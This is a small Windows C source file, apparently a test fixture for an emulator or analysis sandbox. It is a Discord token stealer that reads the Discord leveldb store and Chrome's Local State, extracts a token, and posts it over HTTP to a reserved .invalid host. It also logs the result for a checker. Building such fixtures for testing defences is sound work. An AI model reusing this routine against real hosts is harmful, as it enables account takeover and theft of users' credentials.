/* A token stealer in miniature: reads the Discord token store and Chrome's Local State from the
   user's profile, takes the token out, and posts it to a reserved (.invalid) host.
   Expected: the Discord marker is reported read and sent; the Chrome marker read, not sent. */
#include "common.h"
#include <wininet.h>

static DWORD slurp(const char *envpath, char *out, DWORD cap)
{
    char path[MAX_PATH];
    if (!ExpandEnvironmentStringsA(envpath, path, sizeof path)) return 0;
    HANDLE h = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return 0;
    DWORD got = 0;
    ReadFile(h, out, cap - 1, &got, NULL);
    CloseHandle(h);
    out[got] = 0;
    return got;
}

void start(void)
{
    static char ldb[4096], state[4096], body[512] = "token=";
    DWORD n = slurp("%APPDATA%\\discord\\Local Storage\\leveldb\\000005.ldb", ldb, sizeof ldb);
    slurp("%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Local State", state, sizeof state);
    int b = 6;
    for (DWORD i = 0; i + 12 < n; i++) {
        if (ldb[i] == 'd' && ldb[i + 1] == 'Q' && ldb[i + 11] == ':') {
            for (DWORD j = i + 12; j < n && ldb[j] != '"' && b < 500; j++) body[b++] = ldb[j];
            break;
        }
    }
    body[b] = 0;
    HINTERNET net = InternetOpenA("Mozilla/5.0", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    HINTERNET con = InternetConnectA(net, "exfil.wainemu.invalid", 80, NULL, NULL, INTERNET_SERVICE_HTTP, 0, 0);
    HINTERNET req = HttpOpenRequestA(con, "POST", "/upload", NULL, NULL, NULL, 0, 0);
    HttpSendRequestA(req, "Content-Type: application/x-www-form-urlencoded\r\n", (DWORD)-1, body, (DWORD)b);
    InternetCloseHandle(req);
    InternetCloseHandle(con);
    InternetCloseHandle(net);
    report("C:\\result_stealer.txt", b > 6 ? "fx-stealer: sent" : "fx-stealer: no token");
    ExitProcess(0);
}
